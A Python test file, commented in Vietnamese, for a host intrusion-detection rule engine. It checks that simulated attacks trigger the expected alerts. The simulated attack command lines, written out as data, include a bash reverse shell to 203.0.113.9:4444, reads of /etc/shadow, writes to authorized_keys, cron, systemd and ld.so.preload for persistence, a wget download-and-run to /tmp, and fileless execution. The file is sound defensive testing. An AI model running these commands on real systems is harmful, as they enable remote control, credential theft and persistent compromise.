"""Kiểm thử rule engine trên các sự kiện tổng hợp (luồng đầy đủ: chuẩn hóa -> làm giàu -> rule)."""
import pytest

from ztagent.agent import Agent
from ztagent.rules import RuleEngine, _compile_pred
from ztagent.sim import Host, Sim, O_RDONLY, O_WRONLY, O_CREAT, O_TRUNC, O_APPEND


def run(cfg, build):
    s = Sim()
    h = Host(s)
    build(s, h)
    cfg["baseline"]["enabled"] = False
    a = Agent(cfg, live=False, start_ts=s.t0)
    a.start(s.t0)
    fired = []
    for ev in s.sorted_events():
        for rec in a.handle(ev):
            if rec["zt"]["kind"] == "alert":
                fired += rec["zt"]["rules"].split(",")
    return fired


def test_predicates():
    assert _compile_pred("name", ["ba*"])({"name": "bash"})
    assert not _compile_pred("name_not", ["ba*"])({"name": "bash"})
    assert _compile_pred("cmdline_re", r"/dev/tcp/")({"cmdline": "bash -i >& /dev/tcp/1.2.3.4/4444"})
    assert _compile_pred("dport_not", [22, 443])({"dport": 4444})
    assert _compile_pred("mode_any", ["suid"])({"mode": 0o4755})
    assert _compile_pred("lineage_tag", "network_service")({"tags": {"network_service"}})
    assert _compile_pred("access", ["write"])({"access": ["write", "append"]})
    with pytest.raises(ValueError):
        _compile_pred("khong_ton_tai", 1)


def test_default_rules_load():
    eng = RuleEngine()
    import os
    eng.load_paths([os.path.join(os.path.dirname(__file__), "..", "rules")])
    assert len(eng.rules) >= 50
    assert all(0 <= r.weight <= 1 for r in eng.rules)


def test_webshell_rules(cfg):
    def b(s, h):
        sh = s.exec(h.fpm_w[0], "/bin/sh", "sh -c id")
        s.run(sh, "/usr/bin/id", "id")
    fired = run(cfg, b)
    assert "ZT-EXE-001" in fired and "ZT-EXE-002" in fired


def test_php_sendmail_is_excluded(cfg):
    def b(s, h):
        s.exec(h.fpm_w[0], "/bin/sh", "/bin/sh -c /usr/sbin/sendmail -t -i")
    assert "ZT-EXE-001" not in run(cfg, b)


def test_shadow_read(cfg):
    def b(s, h):
        sess, sh = h.admin_login()
        py = s.exec(sh, "/usr/bin/python3", "python3 -c open('/etc/shadow').read()", euid=0, uid=0)
        s.open(py, "/etc/shadow", O_RDONLY)
        ok = s.exec(sh, "/usr/sbin/unix_chkpwd", "unix_chkpwd admin nullok")
        s.open(ok, "/etc/shadow", O_RDONLY)
    fired = run(cfg, b)
    assert fired.count("ZT-FIL-001") == 1           # unix_chkpwd được loại trừ


def test_account_db_and_package_manager(cfg):
    def b(s, h):
        sess, sh = h.admin_login()
        sp, sed = h.sudo(sh, "/usr/bin/sed", "sed -i s/x/y/ /etc/passwd")
        s.rename(sed, "/etc/sedAbC12", "/etc/passwd")
        sp, apt = h.sudo(sh, "/usr/bin/apt", "apt install foo")
        dp = s.exec(apt, "/usr/bin/dpkg", "dpkg --configure foo")
        s.rename(dp, "/etc/passwd+", "/etc/passwd")
    fired = run(cfg, b)
    assert fired.count("ZT-FIL-002") == 1            # dpkg (package_manager) bị loại trừ


def test_reverse_shell_and_c2(cfg):
    def b(s, h):
        sess, sh = h.admin_login()
        bs = s.exec(sh, "/usr/bin/bash", "bash -c bash -i >& /dev/tcp/203.0.113.9/4444 0>&1")
        s.connect(bs, "203.0.113.9", 4444)
    fired = run(cfg, b)
    for rid in ("ZT-EXE-007", "ZT-NET-001", "ZT-NET-005"):
        assert rid in fired


def test_priv_escalation_rules(cfg):
    def b(s, h):
        sess, sh = h.admin_login()
        sp = s.exec(sh, "/usr/bin/sudo", "sudo -i")
        s.priv(sp, 0, in_exec=True)                     # hợp lệ (sudo)
        bad = s.exec(sh, "/tmp/zt-suidsh", "/tmp/zt-suidsh -p")
        s.priv(bad, 0, in_exec=True)                    # SUID lạ
        ex = s.exec(sh, "/home/admin/exploit", "./exploit")
        s.priv(ex, 0, in_exec=False)                    # leo thang lúc chạy
    fired = run(cfg, b)
    assert "ZT-PRV-003" in fired
    assert fired.count("ZT-PRV-001") == 1
    assert "ZT-PRV-002" in fired


def test_persistence_rules(cfg):
    def b(s, h):
        sess, sh = h.admin_login()
        sp, tee = h.sudo(sh, "/usr/bin/tee", "tee -a /root/.ssh/authorized_keys")
        s.open(tee, "/root/.ssh/authorized_keys", O_WRONLY | O_APPEND | O_CREAT)
        s.open(tee, "/etc/cron.d/backdoor", O_WRONLY | O_CREAT | O_TRUNC)
        s.open(tee, "/etc/ld.so.preload", O_WRONLY | O_CREAT)
        s.open(tee, "/etc/systemd/system/evil.service", O_WRONLY | O_CREAT)
        s.chmod(tee, "/tmp/sh", 0o4755)
        s.open(tee, "/var/log/auth.log", O_WRONLY | O_TRUNC)
    fired = run(cfg, b)
    for rid in ("ZT-FIL-010", "ZT-FIL-008", "ZT-FIL-006", "ZT-FIL-009", "ZT-FIL-017", "ZT-FIL-015"):
        assert rid in fired, rid


def test_logrotate_not_flagged(cfg):
    def b(s, h):
        h.logrotate()
    assert "ZT-FIL-015" not in run(cfg, b)


def test_fileless_and_ptrace(cfg):
    def b(s, h):
        sess, sh = h.admin_login()
        py = s.exec(sh, "/usr/bin/python3", "python3 loader.py")
        s.memfd(py, "x")
        mf = s.exec(sh, "/proc/self/fd/3", "[kworker/0:1]")
        s.ptrace(mf, h.sshd)
        gd = s.exec(sh, "/usr/bin/gdb", "gdb -p 1234")
        s.ptrace(gd, 1234)
    fired = run(cfg, b)
    for rid in ("ZT-MEM-001", "ZT-EXE-006", "ZT-EXE-017", "ZT-PTR-001", "ZT-PTR-003", "ZT-PTR-002"):
        assert rid in fired, rid
    assert fired.count("ZT-PTR-001") == 1


def test_detectors(cfg):
    def b(s, h):
        sh = s.exec(h.fpm_w[1], "/bin/sh", "sh -c recon")
        for c in ("id", "uname", "hostname", "ps", "whoami"):
            s.run(sh, f"/usr/bin/{c}", c, dt=2)
        wg = s.exec(sh, "/usr/bin/wget", "wget http://x/y -O /tmp/y")
        s.connect(wg, "203.0.113.5", 80)
        s.exec(sh, "/tmp/y", "/tmp/y", dt=5)
        py = s.exec(sh, "/usr/bin/python3", "python3 scan.py")
        for port in range(1, 30):
            s.connect(py, "10.0.0.5", port, dt=0.1)
    fired = run(cfg, b)
    for rid in ("DET-DSC", "DET-DLX", "DET-SCN", "DET-KC"):
        assert rid in fired, rid


def test_iouring_rule(cfg):
    def b(s, h):
        sess, sh = h.admin_login()
        x = s.exec(sh, "/tmp/.c", "/tmp/.c")
        s.iouring(x)
        nd = s.exec(sh, "/usr/bin/node", "node app.js")
        s.iouring(nd)
    fired = run(cfg, b)
    assert fired.count("ZT-IOU-001") == 1          # node (libuv) được loại trừ
